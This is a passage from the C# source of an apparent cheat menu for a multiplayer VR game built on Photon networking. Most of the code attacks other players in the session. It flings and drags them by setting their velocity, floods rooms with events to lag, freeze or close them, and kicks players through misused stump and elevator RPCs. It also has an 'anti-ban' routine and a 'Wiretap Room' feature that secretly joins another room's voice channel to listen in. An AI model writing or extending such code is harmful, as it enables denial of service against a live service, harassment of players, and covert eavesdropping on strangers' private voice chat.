                    float offset = 360f / rigs.Length * index;
                    Vector3 targetPosition = References.HeadCollider.transform.position + new Vector3(MathF.Cos(offset + Time.time) * scale, 2, MathF.Sin(offset + Time.time) * scale);

                    SetVelocityPlayer(rig.GetPlayer(), (targetPosition - rig.transform.position) * 1f);
                    RPCProtection();
                    index++;
                }
            }
        }
        public static void GuardianGiveFlyGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > thingdeb)
                {
                    if (lockTarget.rightThumb.calcT > 0.5f)
                    {
                        SetVelocityPlayer(lockTarget.GetPlayer(), lockTarget.headMesh.transform.forward * Movement._flySpeed);
                        RPCProtection();
                    }
                    thingdeb = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianGiveFlyAll()
        {
            if (Time.time > thingdeb)
            {
                thingdeb = Time.time + 0.1f;
                foreach (var plr in Players.ActiveRigs.Where(plr => !plr.isLocal).Where(plr => plr.rightThumb.calcT > 0.5f))
                {
                    SetVelocityPlayer(GetPlayerFromVRRig(plr), plr.headMesh.transform.forward * Movement._flySpeed);
                    RPCProtection();
                }
            }
        }

        public static void GuardianPunchMod()
        {
            if (Time.time > thingdeb)
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    bool leftHand = Vector3.Distance(References.LeftHand.position, rig.headMesh.transform.position) < 0.25f;
                    bool rightHand = Vector3.Distance(References.RightHand.position, rig.headMesh.transform.position) < 0.25f;

                    if (!rig.isLocal && (leftHand || rightHand))
                    {
                        Vector3 vel = rightHand ? References.Player.RightHand.velocityTracker.GetAverageVelocity(true, 0) : References.Player.LeftHand.velocityTracker.GetAverageVelocity(true, 0);

                        SetVelocityPlayer(rig.GetPlayer(), vel);
                        thingdeb = Time.time + 0.1f;

                        if (Manager.GetIndex("Graphic Punch Mod").enabled)
                            Projectile.SendProjectile(ThrowableProjectiles.FindProjectile("Apple"), rig.headMesh.transform.position, Vector3.down * 600f, new Color32(100, 0, 0, 255));
                    }
                }
            }
        }

        public static void GuardianBoxing()
        {
            foreach (VRRig rig1 in Players.ActiveRigs)
            {
                if (Time.time < Projectile.GetBoxingDelay(rig1))
                    continue;

                foreach (var targetDirection in from rig2 in Players.ActiveRigs where rig2 != rig1 where Vector3.Distance(rig2.leftHandTransform.position, rig1.headMesh.transform.position) < 0.25f || Vector3.Distance(rig2.rightHandTransform.position, rig1.headMesh.transform.position) < 0.25f select (rig1.headMesh.transform.position - rig2.headMesh.transform.position) * 20f)
                {
                    SetVelocityPlayer(GetPlayerFromVRRig(rig1), targetDirection);
                    Projectile.SetBoxingDelay(rig1);
                }
            }
        }

        public static void GuardianBringAllGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > flingDelay)
                {
                    foreach (var plr in Players.ActiveRigs.Where(plr => !plr.isLocal))
                        SetVelocityPlayer(GetPlayerFromVRRig(plr), Vector3.Normalize(NewPointer.transform.position - plr.transform.position) * 50f);

                    RPCProtection();
                    flingDelay = Time.time + 0.2f;
                }
            });
        }

        public static void GuardianBringAwayAllGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > flingDelay)
                {
                    foreach (var plr in Players.ActiveRigs.Where(plr => !plr.isLocal))
                        SetVelocityPlayer(GetPlayerFromVRRig(plr), Vector3.Normalize(plr.transform.position - NewPointer.transform.position) * 50f);

                    RPCProtection();
                    flingDelay = Time.time + 0.2f;
                }
            });
        }

        public static void GuardianAntiStump()
        {
            if (Time.time > flingDelay)
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    if (!rig.isLocal)
                    {
                        Vector3 stump = new Vector3(-66f, 12f, -79f);
                        if (Vector3.Distance(stump, rig.transform.position) < 3f)
                        {
                            SetVelocityPlayer(rig.GetPlayer(), (rig.transform.position - stump).normalized * 20f);
                            flingDelay = Time.time + 0.2f;
                        }
                    }
                }
            }
        }
        public static void GuardianEffectSpamHands()
        {
            if (rightGrab)
            {
                if (Time.time > slamDel)
                {
                    if (IsGuardian(Networking.LocalPlayer))
                    {
                        GameMode.ActiveNetworkHandler.NetView.GetView.RPC(flip ? "ShowSlamEffect" : "ShowSlapEffects", RpcTarget.All, References.RightHand.position, new Vector3(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)));
                        RPCProtection();
                        flip = !flip;
                    }
                    else
                        Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                    slamDel = Time.time + 0.05f;
                }
            }
            if (leftGrab)
            {
                if (Time.time > slamDel)
                {
                    if (IsGuardian(Networking.LocalPlayer))
                    {
                        GameMode.ActiveNetworkHandler.NetView.GetView.RPC(flip ? "ShowSlamEffect" : "ShowSlapEffects", RpcTarget.All, References.LeftHand.position, new Vector3(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)));
                        RPCProtection();
                        flip = !flip;
                    }
                    else
                        Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                    slamDel = Time.time + 0.05f;
                }
            }
        }

        public static void GuardianEffectSpamGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > slamDel)
                {
                    if (IsGuardian(Networking.LocalPlayer))
                    {
                        GameMode.ActiveNetworkHandler.NetView.GetView.RPC(flip ? "ShowSlamEffect" : "ShowSlapEffects", RpcTarget.All, NewPointer.transform.position, new Vector3(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)));
                        RPCProtection();
                        flip = !flip;
                    }
                    else
                        Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                    slamDel = Time.time + 0.05f;
                }
            });
        }

        private static float freezeAllDelay;
        public static bool muteOnFreeze;
        private static bool acknowledgedFreeze;
        public static void FreezeServer(float delay = 1f, int eventCount = 11, RaiseEventOptions options = null)
        {
            if (!Networking.InRoom) return;

            if (!acknowledgedFreeze)
            {
                acknowledgedFreeze = true;
                Prompt("Using mods that rely on freezing the server could not work unless a player leaves or joins. Just so you know.", ("Ok", null));
            }

            options ??= new RaiseEventOptions
            {
                Flags = new WebFlags(byte.MaxValue),
                TargetActors = new[] { -1 }
            };

            if (muteOnFreeze)
            {
                for (int i = 0; i < 10; i++)
                    VoiceControl.MuteTarget(options);
            }

            if (Time.time > freezeAllDelay)
            {
                for (int i = 0; i < eventCount; i++)
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(200, new object[] { PluginInfo.DiscordInvite }, options, SendOptions.SendUnreliable);

                RPCProtection();
                freezeAllDelay = Time.time + delay;
            }
        }
        public static void CloseRoom()
        {
            if (!Networking.InRoom) return;
            if (Time.time < closeRoomDelay) return;

            closeRoomDelay = Time.time + 0.1f;

            for (int i = 0; i < 40; i++)
            {
                WebFlags flags = new WebFlags(byte.MaxValue);
                RaiseEventOptions options = new RaiseEventOptions
                {
                    Flags = flags,
                    Receivers = ReceiverGroup.All,
                    CachingOption = EventCaching.AddToRoomCacheGlobal
                };
                byte code = 51;
                PhotonNetwork.RaiseEvent(code, new object[] { PluginInfo.DiscordInvite }, options, SendOptions.SendUnreliable);
            }

            RPCProtection();
        }

        public static void ZaWarudo_enableMethod()
        {
            Libraries.Core.Assets.LoadSoundFromURL($"{PluginInfo.ServerResourcePath}/Audio/Mods/Overpowered/Timestop/start.ogg", "Audio/Mods/Overpowered/Timestop/start.ogg", clip => ZaWarudo_Start = clip);
            Libraries.Core.Assets.LoadSoundFromURL($"{PluginInfo.ServerResourcePath}/Audio/Mods/Overpowered/Timestop/end.ogg", "Audio/Mods/Overpowered/Timestop/end.ogg", clip => ZaWarudo_Stop = clip);
        }
        public static void ZaWarudo()
        {
            if (!Networking.InRoom) return;

            if (rightTrigger > 0.5f)
            {
                if (Manager.GetIndex("No Freeze Za Warudo").enabled)
                {
                    if (!Manager.GetIndex("No Freeze Za Warudo").enabled)
                        ViewSerialization.OverrideSerialization = () => false;

                    if (!zaWarudoTrigger)
                    {
                        if (ZaWarudo_StartCoroutineVariable != null)
                        {
                            Coroutines.instance.StopCoroutine(ZaWarudo_StartCoroutineVariable);
                            ZaWarudo_StartCoroutineVariable = null;
                        }

                        if (ZaWarudo_EndCoroutineVariable != null)
                        {
                            Coroutines.instance.StopCoroutine(ZaWarudo_StartCoroutineVariable);
                            ZaWarudo_EndCoroutineVariable = null;
                        }

                        ZaWarudo_StartCoroutineVariable = Coroutines.instance.StartCoroutine(ZaWarudo_StartCoroutine());
                    }

                    zaWarudoTrigger = true;

                    Movement.LowGravity();

                    if (!Manager.GetIndex("No Freeze Za Warudo").enabled)
                        FreezeServer();
                }
            }
            else
            {
                if (zaWarudoTrigger)
                {
                    if (ZaWarudo_StartCoroutineVariable != null)
                    {
                        Coroutines.instance.StopCoroutine(ZaWarudo_StartCoroutineVariable);
                        ZaWarudo_StartCoroutineVariable = null;
                    }

                    if (ZaWarudo_EndCoroutineVariable != null)
                    {
                        Coroutines.instance.StopCoroutine(ZaWarudo_EndCoroutineVariable);
                        ZaWarudo_EndCoroutineVariable = null;
                    }

                    ZaWarudo_EndCoroutineVariable = Coroutines.instance.StartCoroutine(ZaWarudo_StopCoroutine());
                }

                ViewSerialization.OverrideSerialization = null;
                zaWarudoTrigger = false;
            }
        }

        public static IEnumerator ZaWarudo_StartCoroutine()
        {
            Fun.PlayAudio(ZaWarudo_Start);
            yield return new WaitForSeconds(2.4f);

            float endWhiteFadeTime = Time.time;
            Vector3 originPoint = References.BodyCollider.transform.position;

            while (Time.time < endWhiteFadeTime + 0.2f)
            {
                float t = (Time.time - endWhiteFadeTime) / 0.2f;
                Fun.HueShift(Color.Lerp(Color.clear, Color.white, t));

                TeleportPlayer(originPoint + RandomVector3(t * 0.2f));

                yield return null;
            }

            float purpleFadeTime = Time.time;

            while (Time.time < purpleFadeTime + 2f)
            {
                float t = (Time.time - purpleFadeTime) / 2f;
                Fun.HueShift(Color.Lerp(Color.white, new Color32(120, 47, 196, 100), t));

                TeleportPlayer(originPoint + RandomVector3((1 - t) * 0.2f));

                yield return null;
            }

            TeleportPlayer(originPoint);

            Fun.HueShift(new Color32(120, 47, 196, 100));

            ZaWarudo_StartCoroutineVariable = null;
        }

        public static IEnumerator ZaWarudo_StopCoroutine()
        {
            Fun.PlayAudio(ZaWarudo_Stop);
            yield return new WaitForSeconds(0.5f);

            float purpleFadeTime = Time.time;

            while (Time.time < purpleFadeTime + 1f)
            {
                float t = Time.time - purpleFadeTime;
                Fun.HueShift(Color.Lerp(new Color32(120, 47, 196, 100), new Color32(120, 47, 196, 0), t));

                yield return null;
            }

            Fun.HueShift(Color.clear);

            ZaWarudo_EndCoroutineVariable = null;
        }
        public static void ApplyLagPower(int index)
        {
            lagIndex = index;
            lagAmount = LagAmounts[index];
            lagDelay = LagDelays[index];
        }
        public static void ApplyLagType(int index) => lagTypeIndex = index;

        public static void LagPlayer(object target) => LagManager.Run(target);

        public static void LagGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                LagPlayer(lockTarget.GetPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void LagAll() =>
            LagPlayer(RpcTarget.Others);

        public static void LagAura()
        {
            if (!Networking.InRoom) return;
            List<int> nearbyPlayers = new List<int>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsTagged())
                    nearbyPlayers.Add(GetPlayerFromVRRig(vrrig).ActorNumber);
                else if (nearbyPlayers.Contains(GetPlayerFromVRRig(vrrig).ActorNumber))
                    nearbyPlayers.Remove(GetPlayerFromVRRig(vrrig).ActorNumber);
            }

            if (nearbyPlayers.Count > 0)
                LagPlayer(nearbyPlayers);
        }

        public static void LagOnTouch()
        {
            if (!Networking.InRoom) return;

            List<int> touchedPlayers = new List<int>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!(!rig.IsLocal()))
                    continue;

                if (rig.IsBeingTouched())
                    touchedPlayers.Add(rig.GetPlayer().ActorNumber);
            }

            if (touchedPlayers.Count > 0)
                LagPlayer(touchedPlayers);
        }

        public static bool IsModded(bool notify)
        {
            if (!Networking.InRoom) return false;
            bool modded = ManagerRegistry.NetworkSystem.GameModeString.Contains("MODDED_");
            if (!modded && notify && Time.time > notifyTime)
            {
                Notifications.SendFormat("red", "ERROR", "You are not in a modded gamemode. Use Utilla to create one, or join an already existing modded room.");
                notifyTime = Time.time + 1;
            }
            return modded;
        }

        public static IEnumerator AntiBanRoomDelay()
        {
            yield return new WaitUntil(() => Networking.InRoom);
            yield return new WaitForSeconds(0.5f);

            UpdateModdedLabel();
        }

        public static void UpdateModdedLabel()
        {
            Module label = Manager.GetIndex("Modded Label");
            if (label != null)
                label.displayName = IsModded(false) ? "You are in a modded lobby." : "You are not in a modded lobby.";
        }

        public static void NearbyFollowCommand(GorillaFriendCollider friendCollider, Player player)
        {
            ManagerRegistry.PhotonNetworkController.FriendIDList.Add(player.UserId);

            object[] groupJoinSendData = new object[2];
            groupJoinSendData[0] = ManagerRegistry.PhotonNetworkController.shuffler;
            groupJoinSendData[1] = ManagerRegistry.PhotonNetworkController.keyStr;
            NetEventOptions netEventOptions = new NetEventOptions { TargetActors = new[] { player.ActorNumber } };

            if (friendCollider.playerIDsCurrentlyTouching.Contains(PhotonNetwork.LocalPlayer.UserId) && friendCollider.playerIDsCurrentlyTouching.Contains(player.UserId) && player != PhotonNetwork.LocalPlayer)
                RoomSystem.SendEvent(4, groupJoinSendData, netEventOptions, false);
            else if (!friendCollider.playerIDsCurrentlyTouching.Contains(PhotonNetwork.LocalPlayer.UserId))
                Notifications.SendFormat("red", "ERROR", "You are not in stump.");
        }

        public static IEnumerator StumpKickDelay(Action action, Action action2, float extraDelay = 0f, bool changeQueue = false)
        {
            ManagerRegistry.PhotonNetworkController.FriendIDList.Clear();
            yield return new WaitForSeconds(extraDelay);

            bool joinedRoomPatchEnabled = JoinedRoom.enabled;

            string queueArchive = References.Computer.currentQueue;
            if (changeQueue)
                References.Computer.currentQueue = RandomString();

            action?.Invoke();
            yield return new WaitForSeconds(0.3f);
            action2?.Invoke();
            yield return new WaitForSeconds(1f);

            if (changeQueue)
                References.Computer.currentQueue = queueArchive;

            yield return new WaitForSeconds(30f);

            JoinedRoom.enabled = joinedRoomPatchEnabled;
        }

        public static void CreateKickRoom()
        {
            if (rejoinOnKick)
            {
                Libraries.Networking.Rooms.BroadcastRoom(specificRoom ?? RandomString(), true, ManagerRegistry.PhotonNetworkController.keyToFollow, ManagerRegistry.PhotonNetworkController.shuffler);
                Room.Reconnect();

                return;
            }

            Libraries.Networking.Rooms.CreateRoom(specificRoom ?? RandomString(), kickToPublic, 0, JoinType.JoinWithNearby, true);
        }

        public static void StumpKickGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                NetPlayer player = GetPlayerFromVRRig(gunTarget);
                kickDelay = Time.time + 0.5f;

                if (!References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(player.UserId))
                {
                    Notifications.SendFormat("red", "ERROR", "The player must be in stump.");
                    return;
                }

                if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
                {
                    Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                    return;
                }

                Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
                {
                    ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                    ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                    NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(player));
                    RPCProtection();
                }, () =>
                {
                    CreateKickRoom();
                }));
            }, new GunLibrary.GunSettings { when = () => Time.time > kickDelay });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void StumpKickAll()
        {
            if (Networking.InRoom)
            {
                if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
                {
                    Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                    return;
                }

                Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
                {
                    ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                    ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                    foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(rig.GetPlayer().UserId)))
                        NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(rig.GetPlayer()));

                    RPCProtection();
                }, () =>
                {
                    CreateKickRoom();
                }));
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a room.");
        }

        public static void StumpAntiBan()
        {
            if (!Networking.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "You are not in a room.");
                return;
            }

            if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                return;
            }

            Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
            {
                ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(rig.GetPlayer().UserId)))
                    NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(rig.GetPlayer()));

                RPCProtection();
            }, () =>
            {
                CreateKickRoom();
                Coroutines.instance.StartCoroutine(AntiBanRoomDelay());
            }));
        }

        public static void ElevatorKickGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                elevatorKickDelay = Time.time + 0.5f;

                if (PhotonNetwork.IsMasterClient)
                    SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { gunTarget.GetPlayer().ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
                else
                    ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

                RPCProtection();
            }, new GunLibrary.GunSettings { when = () => Time.time > elevatorKickDelay });
        }

        public static void ElevatorKickAll()
        {
            if (PhotonNetwork.IsMasterClient)
                SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { Receivers = ReceiverGroup.Others }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 2, GRElevatorManager.LowestActorNumberInElevator());
            else
                ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });
        }

        public static void ElevatorKickAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    if (PhotonNetwork.IsMasterClient)
                        SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { nearbyPlayer.GetPlayer().ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
                    else
                        ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

                    RPCProtection();
                }
            }
        }

        public static void ElevatorKickOnTouch()
        {
            if (!Networking.InRoom) return;

            List<VRRig> touchedPlayers = new List<VRRig>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    if (rig.IsBeingTouched())
                    {
                        touchedPlayers.Add(rig);
                    }
                }
            }

            if (touchedPlayers.Count > 0)
            {
                foreach (VRRig rig in touchedPlayers)
                {
                    if (PhotonNetwork.IsMasterClient)
                        SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { rig.GetPlayer().ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
                    else
                        ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

                    RPCProtection();
                }
            }
        }

        public static void CreatePeerBase()
        {
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.TransportProtocol = ConnectionProtocol.Tcp;
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.peerBase = new TPeer()
            {
                DoFraming = true,
                photonPeer = ManagerRegistry.NetworkingClient.LoadBalancingPeer,
                usedTransportProtocol = ConnectionProtocol.Tcp
            };
        }

        public static void UnloadPeerBase()
        {
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.TransportProtocol = ConnectionProtocol.Udp;
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.peerBase = new EnetPeer
            {
                photonPeer = ManagerRegistry.NetworkingClient.LoadBalancingPeer,
                usedTransportProtocol = ConnectionProtocol.Udp
            };

            // Spy Room swaps the PUN transport while connected, so the game's network state machine is left
            // stuck (it still thinks it is in the room). ReturnToSinglePlayer would then hang on its state
            // check, skip SinglePlayerStarted, and leave every rig frozen. Force a clean teardown instead.
            if (PhotonNetwork.InRoom || PhotonNetwork.NetworkClientState != ClientState.Disconnected)
                PhotonNetwork.Disconnect();

            if (ManagerRegistry.NetworkSystem is NetworkSystemPUN networkSystemPun)
                networkSystemPun.ResetSystem();

            VRRigCache.Instance?.OnLeftRoom();
        }

        #region Wiretap Room
        public static bool wiretapping;
        private static readonly List<GameObject> wiretapSpeakers = new List<GameObject>();
        private static Coroutine wiretapCoroutine;
        private static bool wiretapPrevAutoConnect;
        private static bool wiretapPrevAutoLeave;
        private static bool wiretapPrevTransmit;

        public static void PromptWiretapRoom()
        {
            Prompt("What room would you like to wiretap? This joins only its voice room, not the game room.", true, ("Done", () => StartWiretap(keyboardInput.ToUpper())), ("Cancel", () => Manager.Toggle("Wiretap Room")));
        }

        public static void StartWiretap(string roomCode)
        {
            if (wiretapping)
                return;

            if (string.IsNullOrWhiteSpace(roomCode))
            {
                Notifications.SendFormat("red", "ERROR", "You must enter a room code.");
                Manager.Toggle("Wiretap Room");
                return;
            }

            PhotonVoiceNetwork voice = ManagerRegistry.PhotonVoiceNetwork;
            if (voice == null)
            {
                Notifications.SendFormat("red", "ERROR", "The voice client is not available.");
                Manager.Toggle("Wiretap Room");
                return;
            }

            if (!voice.Client.InRoom)
                DestroyWiretapSpeakers();

            wiretapping = true;
            wiretapPrevAutoConnect = voice.AutoConnectAndJoin;
            wiretapPrevAutoLeave = voice.AutoLeaveAndDisconnect;
            voice.AutoConnectAndJoin = false;
            voice.AutoLeaveAndDisconnect = false;

            if (voice.PrimaryRecorder != null)
            {
                wiretapPrevTransmit = voice.PrimaryRecorder.TransmitEnabled;
                voice.PrimaryRecorder.TransmitEnabled = false;
            }

            // The remote voice userData is a PhotonView id from the target's own PUN room, which we are not in,
            // so the default factory finds nothing. A bare speaker links and plays the stream regardless.
            voice.SpeakerFactory = (playerId, voiceId, userData) => CreateWiretapSpeaker(voice, playerId, voiceId);

            if (wiretapCoroutine != null)
                Coroutines.instance.StopCoroutine(wiretapCoroutine);
            wiretapCoroutine = Coroutines.instance.StartCoroutine(WiretapJoinRoutine(voice, roomCode + PhotonVoiceNetwork.VoiceRoomNameSuffix));

            Notifications.SendFormat("purple", "WIRETAP", $"Connecting to the voice room of {roomCode}...");
        }

        public static void StopWiretap()
        {
            if (!wiretapping)
                return;

            wiretapping = false;

            if (wiretapCoroutine != null)
            {
                Coroutines.instance.StopCoroutine(wiretapCoroutine);
                wiretapCoroutine = null;
            }

            PhotonVoiceNetwork voice = ManagerRegistry.PhotonVoiceNetwork;
            if (voice == null)
            {
                DestroyWiretapSpeakers();
                return;
            }

            voice.SpeakerFactory = null;

            if (voice.PrimaryRecorder != null)
                voice.PrimaryRecorder.TransmitEnabled = wiretapPrevTransmit;

            voice.AutoConnectAndJoin = wiretapPrevAutoConnect;
            voice.AutoLeaveAndDisconnect = wiretapPrevAutoLeave;

            wiretapCoroutine = Coroutines.instance.StartCoroutine(RestoreVoiceRoutine(voice));

            Notifications.SendFormat("red", "WIRETAP", "Stopped wiretapping.");
        }

        // Called when the game tears down its voice object (leaving the PUN room or returning to single player).
        // The wiretap voice client is that object, so the tap is already dead; just clear our state and the toggle.
        public static void HandleWiretapLost()
        {
            if (!wiretapping)
                return;

            wiretapping = false;

            if (wiretapCoroutine != null)
            {
                Coroutines.instance.StopCoroutine(wiretapCoroutine);
                wiretapCoroutine = null;
            }

            wiretapSpeakers.Clear();

            Module module = Manager.GetIndex("Wiretap Room");
            if (module != null && module.enabled)
                module.enabled = false;

            Notifications.SendFormat("red", "WIRETAP", "Wiretap stopped because the voice client was reset.");
        }

        private static Speaker CreateWiretapSpeaker(PhotonVoiceNetwork voice, int playerId, byte voiceId)
        {
            GameObject speakerObject = new GameObject($"Wiretap Speaker {playerId}/{voiceId}");
            speakerObject.transform.SetParent(voice.transform, false);

            Speaker speaker = speakerObject.AddComponent<Speaker>();
            speaker.OnRemoteVoiceRemoveAction = removed =>
            {
                if (removed != null && removed.gameObject != null)
                {
                    wiretapSpeakers.Remove(removed.gameObject);
                    UnityEngine.Object.Destroy(removed.gameObject);
                }
            };

            AudioSource source = speakerObject.GetComponent<AudioSource>();
            source.spatialBlend = 0f;
            source.playOnAwake = false;

            wiretapSpeakers.Add(speakerObject);
            return speaker;
        }

        private static void DestroyWiretapSpeakers()
        {
            foreach (GameObject speaker in wiretapSpeakers)
                if (speaker != null)
                    UnityEngine.Object.Destroy(speaker);
            wiretapSpeakers.Clear();
        }

        private static IEnumerator WiretapJoinRoutine(PhotonVoiceNetwork voice, string voiceRoomName)
        {
            if (voice.Client.LoadBalancingPeer.PeerState == PeerStateValue.Disconnected)
            {
                AppSettings settings = new AppSettings();
                PhotonNetwork.PhotonServerSettings.AppSettings.CopyTo(settings);
                if (!string.IsNullOrEmpty(PhotonNetwork.CloudRegion))
                    settings.FixedRegion = PhotonNetwork.CloudRegion;

                if (PhotonNetwork.AuthValues != null)
                    voice.Client.AuthValues = PhotonNetwork.AuthValues.CopyTo(new AuthenticationValues());
                voice.Client.AuthMode = PhotonNetwork.NetworkingClient.AuthMode;
                voice.Client.EncryptionMode = PhotonNetwork.NetworkingClient.EncryptionMode;
                voice.Client.SerializationProtocol = PhotonNetwork.NetworkingClient.SerializationProtocol;

                voice.ConnectUsingSettings(settings);
            }

            float deadline = Time.time + 10f;
            while (wiretapping && voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Joined && Time.time < deadline)
                yield return null;
            if (!wiretapping)
                yield break;

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                deadline = Time.time + 10f;
                while (wiretapping && voice.Client.InRoom && Time.time < deadline)
                    yield return null;
                if (!wiretapping)
                    yield break;
            }

            deadline = Time.time + 10f;
            while (wiretapping && voice.ClientState != ClientState.ConnectedToMasterServer && Time.time < deadline)
                yield return null;
            if (!wiretapping)
                yield break;

            if (!voice.Client.OpJoinRoom(new EnterRoomParams { RoomName = voiceRoomName }))
            {
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
                yield break;
            }

            deadline = Time.time + 10f;
            while (wiretapping && !voice.Client.InRoom && Time.time < deadline)
                yield return null;

            if (!wiretapping)
                yield break;

            if (voice.Client.InRoom)
                Notifications.SendFormat("green", "WIRETAP", $"Listening to voice room {voiceRoomName.Substring(0, voiceRoomName.Length - PhotonVoiceNetwork.VoiceRoomNameSuffix.Length)}.");
            else
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
        }

        private static IEnumerator RestoreVoiceRoutine(PhotonVoiceNetwork voice)
        {
            float deadline = Time.time + 15f;

            // Let any in-flight join settle before leaving, otherwise the leave can be ignored.
            while (Time.time < deadline && (voice.ClientState == ClientState.Joining || voice.ClientState == ClientState.JoiningLobby ||
                   voice.ClientState == ClientState.ConnectingToMasterServer || voice.ClientState == ClientState.ConnectingToGameServer))
                yield return null;

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                while (voice.Client.InRoom && Time.time < deadline)
                    yield return null;
            }

            DestroyWiretapSpeakers();

            if (PhotonNetwork.InRoom)
            {
                while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                    yield return null;

                if (voice.ClientState == ClientState.ConnectedToMasterServer)
                    voice.Client.OpJoinOrCreateRoom(new EnterRoomParams
                    {
                        RoomName = PhotonNetwork.CurrentRoom.Name + PhotonVoiceNetwork.VoiceRoomNameSuffix,
                        RoomOptions = new RoomOptions { IsVisible = false, PublishUserId = true }
                    });
            }
            else if (voice.Client.IsConnected)
                voice.Disconnect();
        }
        #endregion

        public static void ShuttleFollowCommand(Player player)
        {
            ManagerRegistry.PhotonNetworkController.FriendIDList.Add(player.UserId);

